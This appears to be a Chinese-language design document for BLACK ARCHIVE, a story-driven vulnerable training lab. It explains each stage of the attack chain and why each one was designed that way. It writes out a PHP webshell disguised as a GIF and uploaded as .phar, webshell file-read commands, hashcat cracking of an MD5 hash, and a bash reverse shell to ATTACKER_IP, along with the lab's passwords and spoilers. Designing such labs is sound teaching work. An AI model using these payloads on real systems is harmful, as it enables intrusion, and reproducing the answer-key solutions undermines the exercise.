# BLACK ARCHIVE — 攻擊鏈設計文件

> 這份文件是**設計文件**，回答「怎麼設計的」——每個漏洞/線索為什麼在這裡、
> 對應哪個敘事功能、跟哪些既有內容互相印證。裡面也帶著完整的 exploit 指令，
> 但那是為了讓設計說明可以對照實際指令驗證，不是給你照抄的操作記錄。
>
> 如果只想要「打的時候發現了什麼、測試了什麼、成功了什麼、下一步做什麼」
> 這種精簡操作記錄，看 `../Answer/walkthrough.md`——那份不解釋任何設計理由。
>
> 對照文件：`legacy-mechanics.md`（原始 VulnCastle 攻擊鏈凍結記錄）、
> `../Answer/evidence-map.md`（每份證據的敘事功能與已修正的 bug）、
> `characters.md` / `timeline.md` / `truth-map.md`（人物與真相，本資料夾）、
> `../Answer/truth-zh.md` / `../Answer/truth-en.md`（完整故事，敘事體）、
> `player-knowledge-states.md`（玩家在每個階段應該知道什麼）。

---

> **第五十六輪起**：3.3b 節的 `sync.conf` 改為只有 `ledger-sync` 能讀，帳密改從狀態檢查作業的行程參數取得。本文件寫到直接 `cat` 的段落是之前的紀錄，現況見 `../Answer/solution.md` 第 6 步。

> **第二十八輪起**：root 文件、CAIRN 102／104／105、`spartan_designation_crosscheck.txt`、`foia_review_2553.txt`、`reyes_scratch.txt`、`todo.txt` 與 Reyes 的抱怨信都已改寫，不再替玩家說出結論。本文件引用的這些原文若與遊戲內容不同，以遊戲內容與 `../Answer/evidence-map.md` 第二十八輪為準。

## 0. 架構總覽

```
攻擊機 (Kali)
     │
     ▼
┌─── DMZ 172.20.1.0/24 ─────────────────────────────┐
│  frontier  172.20.1.10   host:8080(http) 8025(webmail) │
│  relay     172.20.1.12   無 host port，dual-homed ─────┼──┐
└─────────────────────────────────────────────────────┘  │
                                                           │
┌─── Internal 10.10.0.0/24（internal: true，不對外）───────┘
│  relay   10.10.0.12  (別名 relay.internal)                │
│  archive 10.10.0.15  (別名 cairn.internal，無任何 host port) │
└───────────────────────────────────────────────────────────┘
```

- 三台 host 各自是一個 container，內部用 supervisord 跑多個 process（原本 VulnCastle 是 7 台獨立 container）。
- 只有 `frontier` 對外映射 port（`8080`/`8025`）。`relay` 跟 `archive` 都完全不映射 port 到宿主機 — 從攻擊機的角度，`nmap -p- TARGET` 只看得到 frontier 這兩個 port，relay 跟 archive 都必須先在 frontier 拿到執行權限，再從 container 內部直連對方的 IP 才碰得到（兩者都在 dmz bridge network 上，container 間互通不需要額外的 port mapping）。這是這一輪修正的重點：原本 relay 的 SSH（`2222:22`）直接映射到宿主機，導致第一次全端口掃描就會看到 relay 的服務，破壞「先攻破 DMZ，才發現內部還有一台」的真實感；現在跟 `archive` 的做法一致，逼玩家真的走一次 pivot。
- `archive` 完全不映射 port 到宿主機，只能從 `relay` 所在的 internal network 抵達 — 必須真的建立 pivot。
- 部署指令：`./lab.sh start`，或手動 `docker build -t black-archive-base:latest ./lab/base/ && docker compose -f lab/docker-compose.yml up -d --build`。
- 本文件裡的指令都是在「攻擊機跟受害機是同一台」或「用 docker host 的 LAN IP」兩種情境下都能用，把 `TARGET` 換成你打靶時實際用的 IP 即可（這次部署測試時是 `192.168.3.134` / `192.168.52.135`，視你的網卡而定）。
- **中文版**：`lab/docker-compose.zh.yml` 用同一套 Dockerfile/程式碼，只是帶 `--build-arg LANG=zh`，跑在不同 port（`18080`/`18025`）跟不同的 network/container 名稱，可以跟英文版同時存在。玩家看到的網站文字、notes、webmail、CAIRN 六份文件、SMB 分享裡的文件、最終的 `cairn_disposition_review.txt` 全部翻成中文，但漏洞機制、帳密、案件編號、`transfer_ref`、SSH key 完全不變——中文版就只是換了一層皮的同一個 lab，不是另一個獨立維護的版本。實作方式是把每個 app 裡原本寫死的英文字串抽成 `content_en.*`/`content_zh.*`（PHP/Python/JS 各一份），Dockerfile 在建置時期依 `ARG LANG` 選一份複製成 `content.*`，程式邏輯本身完全不判斷語言；notes/SMB 分享/根目錄文件這類純文字檔案則是整個資料夾複製一份 `-zh` 版本，同樣在建置時期選擇要用哪一份。`smb.conf`、`sync.conf`/`audit_note.txt` 的 credential 相關行、以及兩份 PDF 掃描件（`acquisition_directive_scan.pdf`、`disposition_order_2547-014.pdf`）目前沒有中文版——PDF 視覺掃描件重做的效益太低（內容跟已翻譯的 `.txt`/record 101 重複），先跳過。實際逐頁檢查畫面時抓到兩個真的 bug，都已修好：首頁的 Webmail 快速連結原本寫死 `:8025`，中文版（host port 是 `18025`）會連錯，改成讀 `WEBMAIL_PORT` 環境變數（frontier Dockerfile 預設 `8025`，`docker-compose.zh.yml` 覆寫成 `18025`）；而這個環境變數一開始傳不進 PHP，是因為 php-fpm 預設 `clear_env=yes` 會清掉 worker 的環境變數，改成 `clear_env=no` 才生效。CAIRN 六份文件的標題（`<title>` 跟 dashboard 索引列表）第一輪只翻了內文忘了翻標題，後來也補上了。

---

## 1. 設計原則回顧（為什麼會長這樣）

1. **漏洞機制原封不動沿用 VulnCastle**，只換敘事外皮（原始清單見 `legacy-mechanics.md`，那是凍結記錄，不隨後續修剪更新）。理由見 `BLACK_ARCHIVE_Modification_Plan.md` §19。**這份清單本身在第十三輪後已經不等於目前的實際漏洞集合**——見原則 7。
2. **沒有 CTF 解謎感**：沒有 Base64/ROT/steganography/密碼謎語，所有「解謎」都是資安 enumeration 或劇情層面的交叉比對。
3. **資安 ≠ 唯一難度來源**：這一輪修正後，加入了三個純粹靠推理才能解開的節點（見第 3.3、4.4、5.4 節），不是打完漏洞就結束。
4. **不要 brute force 當主要 progression**：每一組要用到的密碼都有合法的發現管道，見附錄 B。第二十二輪補充：這裡禁的是「對登入頁／SSH 一直猜密碼」這種線上暴力破解——那仍然不是任何一關的預期解。但 webmail 的無鹽 MD5 跟 DB 裡那列 SMB 的 NT hash，是玩家先透過合法管道拿到雜湊（讀 `webmail.py`、讀 `service_accounts` 列）之後，再離線用 hashcat 還原（webmail 那組要先推出登入卡格式，見 2.5），這屬於預期攻擊路徑。離線破解既有雜湊 ≠ 對服務猜密碼，兩者不要混為一談。
5. **Flag 不是 `FLAG{}`**：每個原本的 flag 節點都換成一份真的文件（memo / DB 列 / SMB 檔案 / admin panel 紀錄）。
6. **這不是一個「為了被駭而存在」的環境，是一個真環境，玩家只是恰好在調查它**：這一輪特別加強了訊噪比——搜尋索引從 3 筆加到 7 筆（另外 4 筆是普通對照組；第二十四輪再加 18 筆，現在公開 25 筆）、`/notes/` 從 3 個檔案加到 6 個、webmail 從 3 封信加到 11 封、`service_accounts` 加了 2 筆死線索、SMB 三個分享都各加了 1 份純填充文件。這些新增內容**全部跟劇情/漏洞無關**，目的是讓玩家自己分辨「這個值得看」跟「這只是辦公室的日常雜物」，而不是每個列出來的東西都注定是線索。下面每一節看到「純填充」「死線索」字樣的地方，都是刻意加入的噪音，不是漏改的殘留內容。
7. **一條攻擊鏈，不要多餘的漏洞**（第十三輪起）：每個 host 只保留一條通到下一關的必經路徑；「多選一」的立足點/提權分支、跟主線拿到同一份東西的第二條路、以及打穿也不會給你任何額外資訊的漏洞（純示範用的 SSRF/command injection/path traversal、無認證但完全沒東西可拿的 Redis），一律砍掉，不當「反正留著也沒差」的裝飾。判斷標準：**兩個漏洞如果拿到一樣的東西，只留一個；一個漏洞如果拿完之後沒有任何新資訊、也不是往下一關的必經路，直接砍**。FRONTIER、RELAY 現在都沒有本機 root 提權——兩台的 root 本來就解鎖不了任何東西，留著只是「反正可以打」的兔子洞。細節見 `../Answer/evidence-map.md` 第十三輪。
8. **玩家該是因為在追查才去打漏洞，不是因為看到漏洞形狀就該測**（第十六輪起）：漏洞機制本身不因這條原則而改變，改變的是玩家抵達每個漏洞的理由——案件卡自己露出異常、Case File Intake 被框成案件文件的唯一入口、密碼線索拆成兩份文件讓玩家自己推論、第一次 shell 後立刻有故事回饋而不是只有技術進度。盲測標準：玩過的人如果被問「你為什麼決定測這個」，答案應該是調查動機，不是「反正這是 CTF，有這功能就該測」。細節見 `../Answer/evidence-map.md` 第十六輪。
9. **每個推理節點都要能回答「為什麼是這樣」跟「為什麼不是別的答案」，不能只靠語感**（第二十一輪起）：每個推理節點在這份文件裡都要寫清楚兩件事——(a) 支持結論的具體證據是什麼；(b) 最可能的替代解釋為什麼站不住腳，不能只寫「所以答案是 X」就結束。如果證據真的不足以排除替代解釋，這個節點就必須誠實標成「目前無法確定，需要更多證據」（像 Farrow 的結局、3.4 節的官方稽核矛盾那樣），不能為了讓遊戲看起來「都有答案」硬做出一個實際上站不住腳的結論。細節見 `../Answer/evidence-map.md` 第二十一輪，逐一節點的具體寫法見 4.5 節跟下方 LONGSHORE 身分鏈段落。

---

## 2. ACT I — FRONTIER（172.20.1.10, host:8080 / :8025）

### 第三十六輪之後的順序

打開首頁就進入正題，每個技術動作都先在網頁上看得到理由。流程與推理見 `../Answer/solution.md` 第一節，設計取捨見 `../Answer/evidence-map.md` 第三十六輪。下面 2.2 到 2.6 若與第三十六輪不同，以第三十六輪為準：

- 收件頁由工單 SUP-3306 指出，`.phar` 由 `todo.txt` 加 SUP-3271 推出，不需要掃描或逐一試副檔名。
- `accounts.txt` 在共用筆記有連結，直接寫出登入卡格式。
- Dumont、Brandt 兩封來函從信箱移到案件頁；信箱改放 2547-01-07 固定回覆文字與 2547-02-11 抽頁指示。總數仍是 33 封（當時；第四十六輪之後是 28 封）。
- 拿到 shell 後的第一份回報是 `/var/backups/roster/intake/` 的附件，它直接推翻「遷移假影」。

### 設計意圖
玩家此時只知道 LONGSHORE 給的三個名字（開場委託信現為線上 artifact，`briefing/` 本機目錄已移除）。FRONTIER 要讓玩家從「這三筆資料看起來普通」走到「這系統本身有問題」，但**絕對不能**提到 ONI / SPARTAN-II / Halsey。

### 2.1 Recon
```bash
nmap -sC -sV -p- TARGET
# TARGET 是 docker host 的 IP。只有 frontier 對外映射 port：
# 預期：8080/tcp http (nginx，容器內部是 80，host 映射成 8080)、
#      8025/tcp http (Python BaseHTTPServer, webmail)
# relay 跟 archive 都沒有映射任何 host port，這次掃描完全看不到它們 —
# 這正是重點：從攻擊機的視角，一開始只有一台 server、兩個 port，
# 「這裡還有別的host」是要靠攻破 frontier 之後才會發現的事，不是掃描就送出來的。
```
逛 `http://TARGET:8080/`，側欄有 Home / Notices / Dependent Status Index / Support Tickets / Building Services / Network Diagnostics（Notices 與 Building Services 是純填充；首頁置頂的那則公告除外，它提到 Case File Intake）。Case File Intake 不在側欄上，要自己找出來。

### 2.2 用 LONGSHORE 給的名字做真正的 recon（不是裝飾用頁面）
```bash
curl "http://TARGET:8080/?page=search&q=Okafor"
curl "http://TARGET:8080/?page=search&q=Wren"
curl "http://TARGET:8080/?page=search&q=Farrow"
```
三筆都查得到，回傳真的案件卡（含案件卡圖片、`case_ref`）：
- Eli Okafor — Eridanus II — `OCPA-R4-11902` — Case Closed, Deceased (age 6)
- Talia Wren — Madrigal — `OCPA-R4-11944` — Case Closed, Deceased (age 6)
- Dominic Farrow — Skopje — `OCPA-R4-11887` — Case Closed, Deceased (age 6)

`$DEPENDENT_INDEX` 這個搜尋後端其實有 **25 筆**公開可查的紀錄，不只 LONGSHORE 給的這 3 筆：另外 22 筆是刻意放進去的對照組（最早的 4 筆是 Priya Anand / Marcus Webb / Dana Song / Theo Alvarez，第二十四輪再加 18 筆）——都是普通、平凡的案件，狀態多半是 Active 或搬遷、成年等平凡的結案，沒有任何異常欄位。首頁的「Cases by colony」可以依殖民地瀏覽。玩家如果好奇多搜尋幾個名字，看到的應該是「大部分紀錄都很正常」，這樣 3 筆有問題的紀錄才顯得異常，而不是讓玩家覺得「這整個系統都是為了劇情設計的」。relay 的 MariaDB 裡還有 2 筆（Nadia Oyelaran / Kenji Park）**只存在 DB 裡，這個公開搜尋介面查不到**，屬於 Act II 才會看到的背景資料，見 3.3 節。

**這一輪新增**：LONGSHORE 給的這 3 筆案件卡（搜尋結果列表跟詳細頁都有）現在多一個 `Internal transfer ref:` 欄位（`SPINDLE-7-0119` / `-0142` / `-0087`），其他 4 筆對照組完全沒有這個欄位。玩家不需要先去翻 Support Tickets 才知道「有異常」——只要查過這 3 個名字，自己就會在案件卡上看到一個其他案件都沒有的欄位，這是玩家自己觀察到的第一手異常，不是被 T. Reyes 的工單告知的。todo.txt（見 2.4 節）現在講的是同一件事的精確版本：「這 3 筆是整個索引裡唯一這欄還有值的已結案案件」，用來確認玩家自己看到的東西不是巧合，而不是第一次告知這個事實。

`?q=` 原本有 reflected XSS，`?page=ping` 原本有 command injection，`?page=notes&file=` 原本有 path traversal——這三個都跟 upload 一樣能拿到 www-data，屬於「多選一但拿到同一個東西」，第十三輪已經全部修掉，只留 upload 這一條唯一的立足點（理由見原則 7）。`ping` 頁面本身還在（`escapeshellarg()` + hostname 格式驗證，正常能 ping），`notes` 也還在（`basename()` 擋掉 `../` traversal），只是不再是漏洞。

### 2.3 拿初始立足點（www-data）——上傳頁要先掃出來，只有 `.phar` 繞得過

**先定位**（第二十二輪硬化後）：Case File Intake 這一輪從側欄（`$NAV`）拿掉了，只保留在 `content.php` 的 `$UNLISTED` 路由裡——`?page=upload` 仍然 route，但玩家在首頁看不到它。`/notes/`、`/uploads/` 的 nginx autoindex 也關了（見 2.4）。所以要先用 `ffuf` 掃 `?page=FUZZ` 把隱藏的 `upload` 找出來（或直接猜）。頁面文字維持「案件結案後唯一還能補件的管道」的框架，玩家測它的理由是調查動機，不是「CTF 慣例」。

**副檔名黑名單 + 只有 `.phar` 可執行**（第二十二輪硬化重點）：`?page=upload` 現在有兩層檢查——(1) 副檔名黑名單：`php php3 php4 php5 php6 php7 php8 phps pht phtm phtml inc shtml cgi pl py sh asp aspx jsp htaccess` 全擋，檔名中間出現也算；(2) `getimagesize()` 仍然要求是可解碼的圖片。黑名單**漏了 `.phar`**，而 nginx 的 handler 這一輪從 `\.php$` 放寬成 `\.(php|phtml|phar)$`（fpm 的 `security.limit_extensions` 同步放行 `.php .phtml .phar`，敘事上是舊 Apache vhost 的 AddHandler 清單沒收乾淨）。於是唯一同時「繞過黑名單」又「被 php-fpm 執行」的副檔名就是 `.phar`。其他變形一律回「不允許的檔案類型」（第三十三輪），不再出現看似成功、其實不執行的死路。

payload 用合法 GIF 檔頭（`getimagesize()` 只看檔頭）後接 PHP，存成 `.phar`，手動拼 multipart body（curl `-F` 或 Burp）：
```bash
printf 'GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00<?php system($_GET["c"]); ?>' > shell.phar
curl -F "file=@shell.phar;type=image/gif" "http://TARGET:8080/?page=upload"
curl "http://TARGET:8080/uploads/shell.phar?c=id"   # uid=33(www-data)
```

**第一次拿到程式碼執行後的即時故事回饋 + 密碼來源**：`/var/backups/roster/reyes_scratch.txt`——T. Reyes 自己留下、從沒打算被讀到的私人筆記，不在 `notes/` 目錄底下、nginx 沒有服務這個路徑，`?page=notes&file=` 的 `basename()` 限制也構造性地碰不到它（`../` 會被收斂回 `notes/` 目錄內），**只有真的拿到程式碼執行、能讀任意檔案系統路徑之後才碰得到**。同一個 shell 的另一個關鍵用途是讀 `/opt/webmail/webmail.py`，拿到 webmail 密碼的 MD5 digest（見 2.5）：
```bash
curl "http://TARGET:8080/uploads/shell.phar?c=cat+/var/backups/roster/reyes_scratch.txt"
curl "http://TARGET:8080/uploads/shell.phar?c=cat+/opt/webmail/webmail.py"
```
內容是 2.2 節案件卡上那個新欄位的「人工版驗證」：T. Reyes 自己把整個索引的已結案案件都比對過一輪，確認就是這 3 筆案件、只有這 3 筆帶著 `transfer_ref`，其他已結案案件全部是空的。玩家在拿到第一個 shell 後幾秒鐘內，就能得到一個「只有突破後才確認得到」的故事事實，形成正回饋，而不是純技術上的立足點——但這裡仍然只是「確認異常真的存在、且被人注意到但沒人深究」，不解答異常是什麼，跟 §2.6 的推理節奏一致。

### 2.4 Support Tickets — 建立懷疑 + 找到合法密碼來源
```bash
curl "http://TARGET:8080/?page=notes&file=welcome.txt"
curl "http://TARGET:8080/?page=notes&file=todo.txt"
```
`welcome.txt` 第一次出現「SPINDLE」這個退役系統代號；`todo.txt` 暗示有案件的 transfer reference 對不起來，但被當成「批次匯入的假影」揭過。

**autoindex 關掉了（第二十二輪硬化）**：`/notes/` 跟 `/uploads/` 的 nginx `autoindex` 這一輪改成 `off`，直接 GET 目錄回 **403**。檔案本身還是服務得到（`GET /notes/accounts.txt` → 200），只是不再列目錄——所以玩家不能靠目錄列表一次看光，要嘛早就從別處知道檔名，要嘛用 `ffuf` 掃 `/notes/FUZZ.txt`：
```bash
curl -s -o /dev/null -w '%{http_code}\n' "http://TARGET:8080/notes/"      # 403
curl "http://TARGET:8080/notes/accounts.txt"                              # 200，按名字取
```
`/notes/` 底下的檔案裡，4 個（`parking_permit_renewal.txt`、`elevator_status.txt`、`supply_closet_note.txt`、`t_reyes_annual_review_2546.txt`）是純填充，跟劇情/漏洞無關。`t_reyes_annual_review_2546.txt` 是 T. Reyes 的年度考核，純粹強化他的抱怨語氣，會掛他的頭像。

`accounts.txt`（**第二十二輪從 `credential_rotation_status.txt` 改名**）只回報「terminal/webmail 人員帳號」的輪替狀態：`devuser` 已輪替（死線索）、`deploy` 已停用（死線索），只有 `sysadmin` 還卡在 Security 簽核、還在用範本預設值。`backup` 帳號不在這份清單裡，它的密碼只能靠 3.3 節 relay 的 `service_accounts` 另外找到。

**密碼不再寫在文件裡（第二十二輪硬化重點）**：舊版是把 `admin123` 拆成 `accounts.txt`（哪個帳號沒輪替）+ `welcome.txt`（範本預設值是什麼）兩份合起來推。這一輪更進一步——`accounts.txt` 只說 `sysadmin` 還在用登入卡上的預設密碼，`welcome.txt` 只說預設值由單位和一個抽出來的號碼組成。**任何文件都不含明文密碼**；真正拿到密碼的唯一路徑是 2.5 節：用 webshell 讀出 webmail 原始碼裡存的無鹽 MD5 digest，再配合推出來的登入卡格式離線破解（第三十三輪）。兩半缺一不可，不是暴力猜登入（見原則 4）。

### 2.5 Webmail（8025）— 破 MD5 digest 拿密碼
```bash
# (前置) 用 2.3 的 webshell 讀原始碼
curl "http://TARGET:8080/uploads/shell.phar?c=cat+/opt/webmail/webmail.py"
```
`webmail.py` 的 `USERS` 這一輪不存明文、改存**無鹽 MD5**（敘事：稽核後 provisioning 把密碼改成 hash 存，但只是把原值 md5 一下，沒加鹽）：
```python
USERS = {
    "sysadmin": "5c7da212ccd2405e03e3857b5223e504",   # unsalted md5
    "devuser":  "09c22362404c714872bd726ab42a6bef",   # 已輪替，死線索
}
# 登入檢查：md5(pw) == digest
```
`accounts.txt`（支援工單頁的共用筆記有連結）寫明範本是「大樓-分機-八個隨機數字」；工單 SUP-3266 的 Records 登入卡 `B4-4120-` 可以對照。同一份筆記說 `sysadmin` 是服務台的共用帳號、還在用當初那張卡。通訊錄上服務台在 Building 2，分機 4301，所以密碼是 `B2-4301-` 加八個數字。工單 SUP-3266 與 `todo.txt` 是同一件事的旁證。用這個格式做 mask 破解：
```bash
echo 5c7da212ccd2405e03e3857b5223e504 > h.txt
hashcat -m 0 -a 3 h.txt 'B2-4301-?d?d?d?d?d?d?d?d'   # → B2-4301-70122611
curl -c cookie.txt -X POST http://TARGET:8025/login --data "user=sysadmin&pass=B2-4301-70122611"   # 302 -> /inbox
```
`sysadmin / B2-4301-70122611` **只開 webmail**——各主機密碼不再重用（第二十二輪拆開了舊版「`admin123` 到處通」）。`devuser` 的 digest 用不到（帳號已輪替）。

**早先清掉的兩條冗餘旁路**：webmail 原本有 `/debug` 洩漏 env var、以及 `/inbox` 完全沒 session 驗證兩條「不用密碼讀信箱」的路，第十七輪已經移除/補上 session cookie。第三十三輪再堵一條：信件內容 `content.py` 改成只有 `webmail` 系統帳號能讀，`www-data` 讀不到。現在讀信箱唯一的路就是破出來的 `B2-4301-70122611`。

登入後看 `/inbox`（**共 28 封信**，第一次登入約半分鐘後，郵件閘道會再送進 1 封填充信）。其中有 **7 封跟劇情/漏洞有關**，其他都是刻意加的填充信件（合規訓練提醒、停水通知、電梯維修、印表機耗材、印表機抱怨、午餐訂購閒聊、patch window 通知、物料補貨、門禁卡停用，加上 3 封 2555 年的近期信件——新印表機、Q1 費用報告、消防演習——確保這個信箱看起來是「現在還在用」，不是一個停在 2547 年的歷史快照；第二十四輪再加 15 封，日期分布在 2548 到 2555 年）——玩家要自己從一堆無聊的辦公室信件裡認出哪幾封重要，這是這輪特別加強的「訊噪比」設計，不是隨便塞信件湊數。

七封關鍵信（依收件時間混雜在其他信件中間，不會排在一起）：
1. "LEDGER Terminal Access" — 先丟一個死線索帳號 `svc-relay / R3lay!Access9`（信裡說已停用），但同一封信接著交代 **SYS-4419**：gateway 的 SSH 認證跟 ROSTER 拆開後，RELAY 上共用的值班登入 `sysadmin` 被重設成臨時密碼 **`Ldgr-Duty#4471`**——這才是進 RELAY 的鑰匙，跟 webmail 的 `B2-4301-70122611` 不是同一組（第二十二輪：各主機密碼不再重用）。也正確指出目標是 `relay.internal`。
2. "LEDGER sandbox refresh" — `root / S3cretDB!2024`，跟後面 RELAY 的 DB root 密碼**互相驗證**（多來源交叉確認同一組密碼，強化玩家信心）。
3. "New Case Handler Onboarding" — 第四十六輪起，信裡只剩臨時密碼；以下這段說法移到公開網站的公告 REC-2547-006：官方說法定調「這只是 SPINDLE 遺留的匯入假影」，跟 todo.txt 的說法一致，替後面的官方稽核回應（3.4 節）先埋一個伏筆。
4. "RE: RE: SPINDLE decommission - final sign-off checklist" — 巢狀引言的多部門工單串（Compliance 的 S. Andrade、Records 的 N. Okafor、Systems 的 T. Reyes 各答一段），N. Okafor 在裡面**當下**就抱怨過 transfer_ref 對不起來、被上級用「已知的migration artifact」打發——這是玩家在 Act I 就能看到、但要到 Act III 才會意識到重要性的伏筆，也是 N. Okafor 這個名字第一次出現在玩家眼前。
5. "you're not going to believe this" — T. Reyes 對同事私人抱怨：跟主管反映 transfer_ref 異常，得到「跟複製貼上一樣，一字不改」的官方說法——表面看是他個人在發牢騷，實際上是**點名「官方說法異常一致」這件事本身**的關鍵一句，跟下面兩封殖民地行政公文一起構成 §2.6 推理節點的材料。之前幾輪一直把這封歸類成純填充閒聊信，這輪重新定義成推理素材。
6. "RE: Case status inquiry - OCPA-R4-11902" — Records 回覆 Eridanus II 殖民地行政單位的 V. Dumont，語氣公式化地打發掉一個「代表某個 constituent」多年來反覆詢問 Eli Okafor 這筆已結案案件的外部詢問。
7. "RE: Follow-up - dependent case OCPA-R4-11944" — 同樣的模式，換了一個殖民地（Madrigal）、換了一個行政單位聯絡人（J. Brandt），對象是 Talia Wren 的案件，Records 的回應甚至提到「這已經是回覆你們單位第二次問一樣的問題了」。

### 2.6 【推理節點 0】官方統一話術，跟誰還在持續關注這三個案子

這是這一輪為了平衡「資安 vs 推理」比重新增的節點——Act I 原本純粹是技術性的 enumeration（找立足點、找密碼），沒有任何需要玩家自己下判斷的推理節點，跟 Act II（3.4 節）、Act III（4.4/4.5/4.5b 三個節點）的密度不成比例。這裡的推理不需要任何 Act II/III 才有的資料，純粹用 Act I 自己已經給的三組獨立線索：

1. **搜尋結果的比例本身就是異常**：25 筆公開紀錄裡，剛好只有 LONGSHORE 給的這 3 筆是「Case Closed - Deceased (age 6)」，其他 22 筆是 Active 或平凡的結案——玩家如果多搜幾個名字，會自己注意到這 3 筆在統計上就是格格不入。
2. **官方說法異常統一**：`welcome.txt`、`todo.txt`、webmail 的 "New Case Handler Onboarding" 這三個完全獨立的來源（給新人的口頭傳承、系統人員的私人待辦、Records 對全體 handler 的正式公告），對同一件事的說法用詞不同、意思相同——「這只是 SPINDLE 遷移留下的東西，不用管」。真正逐字相同的是當面問到的回答：T. Reyes 私人信（"you're not going to believe this"）裡主管的答覆、N. Okafor 在除役工單串裡得到的答覆，都是「已知的遷移假影」；拿到 shell 之後，`reyes_scratch.txt` 還有三次一樣的紀錄。第二十八輪起文件不再點出這個一致性，要玩家自己對照。
3. **這個「假影」剛好黏著 LONGSHORE 名單裡的其中兩個案子，而且黏了很多年**：兩封殖民地行政單位的公文（Dumont / Brandt）分別在詢問 Okafor 跟 Wren 的案子，兩邊都被 Records 用幾乎一樣的公式化語言打發，而且都明確提到「這不是第一次問了」「已經持續好幾年」。如果 SPINDLE 遷移的資料異常真的只是隨機的批次匯入雜訊，不會剛好是 LONGSHORE 名單裡的名字持續吸引外部單位跨年詢問——第三個名字（Farrow）這裡沒有對應的公文，玩家看到的是「三筆裡至少兩筆」這種不完美但仍然顯著的統計訊號，不是刻意湊好的三對三。

玩家在這裡應該得出的結論，不是「官方在說謊」（那要到 Act II/III 才有實質證據），而是**「官方的說法太一致、太方便，一致到不像自然發生的」**——這是一個建立懷疑的節點，不是給答案的節點，跟後面 3.4/4.4/4.5/4.5b 節「證據互相矛盾、遊戲不告訴你誰對」的處理方式一致，不會提前劇透。（Dominic Farrow 這裡刻意不給對應的殖民地行政公文——三個名字裡留一個沒有這條支線，避免玩家覺得「每個名字都剛好有一封對應的信」太過工整，像是硬湊出來的規律。）

**為什麼「純屬巧合」站不住腳，但「官方在說謊」也還站不住腳**：Reyes 跟 Okafor 分屬不同單位，各自去問，得到的字句卻一模一樣——這是巧合說法的第一個破口。但即使措辭統一證明了「有人在統一口徑」，也還沒證明「統一的口徑是假的」：也可能真的就是一次批次匯入雜訊，只是剛好被寫進標準話術範本、大家照樣複製貼上，這種官僚惰性完全合理，不需要陰謀就能解釋統一措辭本身。真正讓「純屬雜訊」站不住腳的，是第 3 點的統計訊號（剛好黏著 LONGSHORE 名單裡的名字、剛好持續好幾年）——雜訊不會系統性地只黏著特定幾個名字。這正是這個節點停在「懷疑」而不是「結論」的原因：現有證據排除得掉「這是隨機雜訊」，但排除不掉「這是官僚惰性複製貼上，剛好蓋住了真正有問題的案子」與「這是刻意的統一說法」兩者之間的差別——這個差別要到 Act II/III 才有實質證據可以判斷。

### Act I 結論（玩家此時應該知道的）
三筆名字是真的、系統裡有個叫 SPINDLE 的退役系統、有個叫 LEDGER 的內部系統、破出一組 webmail 密碼 `sysadmin/B2-4301-70122611`、並從信箱拿到進 RELAY 的 SSH 密碼 `Ldgr-Duty#4471`；而且應該已經對「這只是遷移假影」這句官方說法產生懷疑——不是因為看到了矛盾的證據（那是 Act II 的事），而是因為這句話太一致、用得太剛好，剛好只蓋住這三個名字。**還不知道** ONI 涉入這起案件、不知道 Section III 這個內部單位，也不知道這起案件跟 SPARTAN-II 有什麼關係，更還沒有任何實質證據能反駁官方說法。

---

## 3. ACT II — RELAY（dmz: 172.20.1.12 / internal: 10.10.0.12，無 host port）

> 第三十七輪起，登入後先看到 `~/duty_log.txt`，下面每一步的理由都在裡面。資料庫從 `localhost` 也能用同一組密碼登入，API 會註明自己不完整，中文版的資料庫內容是中文。以下若有不同，以此為準。

### 設計意圖
玩家第一次意識到「這不只是資料錯誤，是被刻意搬走的資料」。ONI Section III / Cmdr. Petrov 第一次出現。同時這裡也是「先攻破 frontier 才能碰到 relay」這個 pivot 動作真正發生的地方——relay 完全不對外開 port，SSH 只能從已經在 dmz 網段裡的機器（也就是 frontier）連進去。

### 3.1 從 FRONTIER 取得的立足點做 pivot
先在 2.3 節任一條路拿到 frontier 上 `www-data` 的執行權限，但那是靠 URL 參數執行單一指令的 webshell，沒有真正的互動式終端機，直接打 `ssh` 會卡在密碼互動提示上。要先把它升級成一個真正的互動式 shell：
```bash
# 1. 從 webshell 開一個 bash reverse shell 回自己的 nc listener
nc -lvnp 4444        # 攻擊機這邊先聽
curl "http://TARGET:8080/uploads/shell.phar?c=bash+-c+'bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261'"

# 2. reverse shell 接到之後升級成真正的 TTY（frontier 的 base image 有 python3）
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z 回攻擊機，再：
stty raw -echo; fg
export TERM=xterm

# 3. 現在有真正的互動式終端機了，直接 ssh 進 relay（dmz 網段內互通，不用任何 port 映射）
ssh sysadmin@172.20.1.12        # 或 ssh sysadmin@relay.internal
# 密碼：Ldgr-Duty#4471（webmail SYS-4419 那封信給的，不是 webmail 的 B2-4301-70122611——各主機一組）
```
relay 是 dual-homed：DMZ 側 `172.20.1.12`、Internal 側 `10.10.0.12`。SSH 進去之後，這台機器本身也在 172.20.1.0/24 上，如果你不想每次都真的 SSH 進去，其實可以直接從 frontier 的 container 對 relay 的 dmz IP 做內部掃描，直連 relay 的 `3000`（API）、`3306`（MariaDB）——因為 dmz 是普通 bridge network，同網段互通，這是刻意保留的「已經在內網就能少走一步」彈性，不是必經路徑；但要讀 relay 本機檔案系統（`/etc/ledger/sync.conf`，見 3.3b）還是需要真正的 shell。

### 3.2 LEDGER API（relay 的 3000 port，只在 internal-facing，不對 host 開 port）
```bash
curl http://127.0.0.1:3000/                       # 列出全部 endpoint（在 relay 本機執行；從 frontier 直連則用 172.20.1.12:3000）
curl http://127.0.0.1:3000/api/cases               # 列出全部案件，但只有 id/name/colony 摘要
curl http://127.0.0.1:3000/api/cases/1              # 完整紀錄（IDOR：無授權檢查）— Eli Okafor，帶 transfer_ref: SPINDLE-7-0119
curl http://127.0.0.1:3000/api/cases/5              # 完整紀錄不是案件，是系統帳號：ledger-cairn-sync
curl http://127.0.0.1:3000/api/health                # internal_services.archive_fileshare 只回 "degraded"，不再直接給 hostname/port
```
